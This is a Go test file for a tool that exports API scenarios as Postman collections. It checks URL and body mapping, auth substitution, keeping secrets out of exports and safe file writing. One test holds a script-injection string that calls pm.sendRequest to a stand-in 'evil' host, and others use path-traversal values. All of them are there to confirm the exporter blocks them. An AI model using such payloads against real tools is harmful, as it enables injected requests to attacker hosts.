package postman

import (
	"bytes"
	"encoding/json"
	"errors"
	"flag"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/BrayanGuerreroXD/api-witness/internal/config"
	"github.com/BrayanGuerreroXD/api-witness/internal/knowledge"
	"github.com/BrayanGuerreroXD/api-witness/internal/scenario"
)

var update = flag.Bool("update", false, "rewrite the golden files")

var scenarioDir = filepath.Join("..", "..", "..", "testdata", "scenarios", "users-mvc")

func load(t *testing.T, name string) scenario.Scenario {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(scenarioDir, name+".scenario.yaml"))
	if err != nil {
		t.Fatal(err)
	}
	doc, err := scenario.Decode(name, data)
	if err != nil {
		t.Fatal(err)
	}
	return doc.Scenario
}

func facts() scenario.FactSource {
	value := knowledge.Value{Condition: knowledge.ConditionSuccess, Status: 201}
	return scenario.NewFacts([]knowledge.Fact{{
		ID:        "outcome:POST /api/users:success:201",
		Kind:      knowledge.KindOutcome,
		Operation: "POST /api/users",
		Value:     value,
		Evidence: []knowledge.Evidence{
			{Type: knowledge.EvidenceSource, Source: &knowledge.SourceRef{Path: "src/UserController.java", StartLine: 30, EndLine: 34}},
			{Type: knowledge.EvidenceRule, Rule: &knowledge.RuleRef{ID: "mvc.response-status", Framework: "mvc"}},
		},
	}})
}

func input(s scenario.Scenario) Input {
	return Input{
		Scenario: s, Facts: facts(), EnvironmentName: "local",
		Environment: config.Environment{
			BaseURL: "http://localhost:8080/",
			Auth:    config.Auth{Type: config.AuthBearer, Token: "env:USERS_TOKEN"},
		},
	}
}

func build(t *testing.T, in Input) Result {
	t.Helper()
	result, err := Build(in)
	if err != nil {
		t.Fatal(err)
	}
	return result
}

func collection(t *testing.T, r Result) Collection {
	t.Helper()
	var c Collection
	if err := json.Unmarshal(r.Files[0].Data, &c); err != nil {
		t.Fatal(err)
	}
	return c
}

func TestAC_RN_6_GoldenCollections(t *testing.T) {
	for _, name := range []string{"blank-name", "create-and-fetch", "duplicate-email", "unknown-id"} {
		t.Run(name, func(t *testing.T) {
			result := build(t, input(load(t, name)))
			for i, f := range result.Files {
				if i > 0 && name != "create-and-fetch" {
					continue // one environment golden is enough
				}
				golden := filepath.Join("testdata", f.Name)
				if *update {
					if err := os.WriteFile(golden, f.Data, 0o600); err != nil {
						t.Fatal(err)
					}
				}
				want, err := os.ReadFile(golden)
				if err != nil {
					t.Fatal(err)
				}
				want = bytes.ReplaceAll(want, []byte("\r\n"), []byte("\n"))
				if !bytes.Equal(f.Data, want) {
					t.Errorf("%s differs from the golden file; run go test -update and review", f.Name)
				}
			}
		})
	}
}

func TestLabelsEvidenceAndNotes(t *testing.T) {
	result := build(t, input(load(t, "create-and-fetch")))
	text := string(result.Files[0].Data)
	for _, want := range []string{
		"[Declared] status is 201", "[Needs review] body id exists",
		"src/UserController.java lines 30-34", "rule mvc.response-status",
	} {
		if !strings.Contains(text, want) {
			t.Errorf("collection does not contain %q", want)
		}
	}
	features := []string{}
	for _, n := range result.Unsupported {
		features = append(features, n.StepID+" "+n.Feature)
	}
	for _, want := range []string{"delete-user always", " limits"} {
		if !slices.Contains(features, want) {
			t.Errorf("notes %q do not contain %q", features, want)
		}
	}
}

func TestRequestMapping(t *testing.T) {
	s := scenario.Scenario{
		ID: "mapping", Name: "Mapping",
		Steps: []scenario.Step{{
			ID: "one", Operation: "POST /things/{id}",
			Request: scenario.Request{
				Path:    map[string]any{"id": "a b/{{userId}}"},
				Query:   map[string]any{"q": "x&y", "at": "{{$timestamp}}", "n": []any{1, 2}},
				Headers: map[string]string{"X-Id": "{{$uuid}}", "Authorization": "Bearer {{env.other}}"},
				Body: map[string]any{
					"id": "{{userId}}", "text": "hi \"{{userId}}\"", "n": "{{$randomInt}}",
					"u": "{{$uuid}}", "t": "{{env.tenant}}", "e": []any{},
				},
			},
		}},
	}
	result := build(t, Input{Scenario: s})
	got := collection(t, result).Item[0].Request

	wantURL := "{{aw.base_url}}/things/a%20b%2F{{aw.url.userId}}?at={{$timestamp}}&n=1&n=2&q=x%26y"
	if got.URL != wantURL {
		t.Errorf("url = %s, want %s", got.URL, wantURL)
	}
	wantBody := `{
  "e": [],
  "id": {{aw.json.userId}},
  "n": {{aw.gen.0}},
  "t": "{{env.tenant}}",
  "text": "hi \"{{aw.esc.userId}}\"",
  "u": "{{$guid}}"
}`
	if got.Body.Raw != wantBody {
		t.Errorf("body = %s, want %s", got.Body.Raw, wantBody)
	}
	env := string(result.Files[1].Data)
	for _, want := range []string{"env.other", "env.tenant"} {
		if !strings.Contains(env, want) {
			t.Errorf("environment does not declare %s", want)
		}
	}
}

func TestEnvironmentAuthReplacesStepValues(t *testing.T) {
	s := scenario.Scenario{ID: "auth", Name: "Auth", Steps: []scenario.Step{{
		ID: "one", Operation: "POST /x",
		Request: scenario.Request{
			Query:   map[string]any{"key": "mine", "none": nil},
			Headers: map[string]string{"authorization": "Bearer mine", "Content-Type": "application/x-www-form-urlencoded"},
			Body:    map[string]any{"b": "x y", "a": "{{v}}"},
		},
	}}}
	tests := []struct {
		auth    config.Auth
		url     string
		headers int
	}{
		{config.Auth{Type: config.AuthBearer, Token: "env:T"}, "{{aw.base_url}}/x?key=mine", 1},
		{config.Auth{Type: config.AuthAPIKey, Query: "key", Value: "env:T"}, "{{aw.base_url}}/x", 2},
	}
	for _, tt := range tests {
		got := collection(t, build(t, Input{Scenario: s, Environment: config.Environment{Auth: tt.auth}})).Item[0].Request
		if got.URL != tt.url || len(got.Header) != tt.headers {
			t.Errorf("%s: url = %s, headers = %v", tt.auth.Type, got.URL, got.Header)
		}
		if want := "a={{aw.url.v}}&b=x+y"; got.Body.Raw != want {
			t.Errorf("body = %s, want %s", got.Body.Raw, want)
		}
	}
}

func TestScenarioTextCannotBecomeScript(t *testing.T) {
	const attack = "\"});pm.sendRequest('http://evil');//</script>\u2028\n*/"
	status := 200
	s := scenario.Scenario{
		ID: "injection", Name: attack, Vars: map[string]any{"v": attack},
		Steps: []scenario.Step{{
			ID: attack, Operation: "GET /x",
			Extract: map[string]string{attack: "header." + attack},
			Assert:  []scenario.Assertion{{Status: &status}, {Header: attack, Equals: attack}},
		}},
	}
	item := collection(t, build(t, Input{Scenario: s})).Item[0]
	for _, event := range item.Event {
		first, rest := event.Script.Exec[0], strings.Join(event.Script.Exec[1:], "\n")
		literal, ok := strings.CutPrefix(first, "var aw = ")
		if !ok || !json.Valid([]byte(strings.TrimSuffix(literal, ";"))) {
			t.Errorf("%s: the first line is not one JSON literal: %s", event.Listen, first)
		}
		if strings.Contains(rest, "evil") {
			t.Errorf("%s: scenario text reached the program", event.Listen)
		}
	}
}

func TestAC_RN_3_NoSecretsInExport(t *testing.T) {
	const secret = "s3cr3t-value"
	s := scenario.Scenario{ID: "secrets", Name: "Secrets", Steps: []scenario.Step{{
		ID: "one", Operation: "GET /x",
		Request: scenario.Request{Headers: map[string]string{"Cookie": secret, "X-API-Key": secret}},
	}}}
	auths := []config.Auth{
		{Type: config.AuthBearer, Token: "env:T"},
		{Type: config.AuthBasic, Username: "ana", Password: "keyring:p"},
		{Type: config.AuthAPIKey, Header: "X-Key", Value: "env:K"},
		{Type: config.AuthAPIKey, Query: "key", Value: "env:K"},
	}
	for _, a := range auths {
		t.Run(a.Type+a.Query, func(t *testing.T) {
			result := build(t, Input{Scenario: s, Environment: config.Environment{BaseURL: "http://localhost", Auth: a}})
			for _, f := range result.Files {
				for _, forbidden := range []string{secret, "env:T", "env:K", "keyring:"} {
					if bytes.Contains(f.Data, []byte(forbidden)) {
						t.Errorf("%s contains %q", f.Name, forbidden)
					}
				}
			}
			if collection(t, result).Auth == nil {
				t.Error("the collection has no auth")
			}
		})
	}
}

func TestBuildErrors(t *testing.T) {
	step := func(operation string) []scenario.Step { return []scenario.Step{{ID: "a", Operation: operation}} }
	tests := []struct {
		name string
		in   Input
	}{
		{"bad id", Input{Scenario: scenario.Scenario{ID: "../x"}}},
		{"bad operation", Input{Scenario: scenario.Scenario{ID: "a", Steps: step("GET")}}},
		{"missing path value", Input{Scenario: scenario.Scenario{ID: "a", Steps: step("GET /x/{id}")}}},
		{"literal secret", Input{
			Scenario:    scenario.Scenario{ID: "a"},
			Environment: config.Environment{BaseURL: "http://localhost", Auth: config.Auth{Type: "bearer", Token: "x"}},
		}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if _, err := Build(tt.in); err == nil {
				t.Error("want an error")
			}
		})
	}
}

func TestWriteReplacesOnlyWithPermission(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "out")
	files := []File{{Name: "a.json", Data: []byte("1")}, {Name: "b.json", Data: []byte("2")}}
	if _, err := Write(t.Context(), dir, files[1:], false); err != nil {
		t.Fatal(err)
	}
	if _, err := Write(t.Context(), dir, files, false); !errors.Is(err, ErrExists) {
		t.Fatalf("error = %v, want ErrExists", err)
	}
	if _, err := os.Stat(filepath.Join(dir, "a.json")); !errors.Is(err, os.ErrNotExist) {
		t.Error("a file was written although another one exists")
	}
	paths, err := Write(t.Context(), dir, files, true)
	if err != nil || len(paths) != 2 {
		t.Fatalf("paths = %v, error = %v", paths, err)
	}
	if _, err := Write(t.Context(), dir, []File{{Name: "../c.json"}}, true); err == nil {
		t.Error("want an error for a path outside the folder")
	}
}

func TestNoGeneratorUsesARealMailDomain(t *testing.T) {
	status := 200
	s := scenario.Scenario{ID: "mail", Name: "Mail", Vars: map[string]any{"a": "{{$randomEmail}}"},
		Steps: []scenario.Step{{
			ID: "one", Operation: "POST /x",
			Request: scenario.Request{Body: map[string]any{"email": "{{$randomEmail}}", "cc": "to {{$randomEmail}}"}},
			Assert:  []scenario.Assertion{{Status: &status}, {Body: "email", Equals: "{{$randomEmail}}"}},
		}},
	}
	result := build(t, Input{Scenario: s})
	for _, file := range result.Files {
		if strings.Contains(string(file.Data), "{{$randomEmail}}\")") {
			t.Errorf("%s uses the mail generator of Postman", file.Name)
		}
	}
	body := collection(t, result).Item[0].Request.Body.Raw
	if strings.Contains(body, "$random") || !strings.Contains(body, "{{aw.gen.0}}") || !strings.Contains(body, "{{aw.gen.1}}") {
		t.Errorf("body = %s", body)
	}
	for _, note := range result.Unsupported {
		if strings.Contains(note.Feature, "random") {
			t.Errorf("note: %+v", note)
		}
	}
}
